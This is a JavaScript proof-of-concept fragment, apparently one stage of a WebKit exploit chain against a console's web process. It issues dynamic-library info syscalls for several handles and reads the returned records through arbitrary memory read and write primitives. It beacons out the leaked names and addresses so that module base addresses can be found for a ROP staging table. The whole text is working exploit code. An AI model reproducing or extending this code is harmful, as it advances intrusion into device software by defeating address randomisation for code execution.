function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

// Frame 6: per-handle dynlib enumeration. 593(0) answered (NKWebProcess.self)
// but its record carries no base. Non-zero handles may answer with their own
// records - the module map (libkernel, WebKit, libc bases) would complete
// the ROP staging table.
function poc_run() {
  const HANDLES = [1, 2, 3, 4, 5, 6];
  const N = HANDLES.length;

  const infos = [];
  for (let i = 0; i < N; i++) {
    const p = malloc(0x200);
    write32(p, 0x160);
    infos.push(p);
  }

  const plan = [];
  for (let i = 0; i < N; i++) {
    plan.push(poc_syscall(0x251, [HANDLES[i], infos[i]]));
  }

  setTimeout(() => {
    try {
      for (let i = 0; i < N; i++) {
        const slot = (i + 1) * 8;
        const ret = BigInt(stage_view.getUint32(RESULT_OFF + slot + 4, true)) * 4294967296n +
          BigInt(stage_view.getUint32(RESULT_OFF + slot, true));
        const name = read_string(infos[i] + 8, 24);
        let tail = '';
        for (let o = 0x100; o <= 0x118; o += 4) {
          tail += read32(infos[i] + o).toString(16).padStart(8, '0');
        }
        beacon('DLH' + HANDLES[i], 'ret=' + ret + '|name=' + name + '|' + tail);
        flush_beacons();
      }
    } catch (e) {
      beacon('ERR_ERR', String(e));
      flush_beacons();
    }
  }, 2000);

  return plan;
}
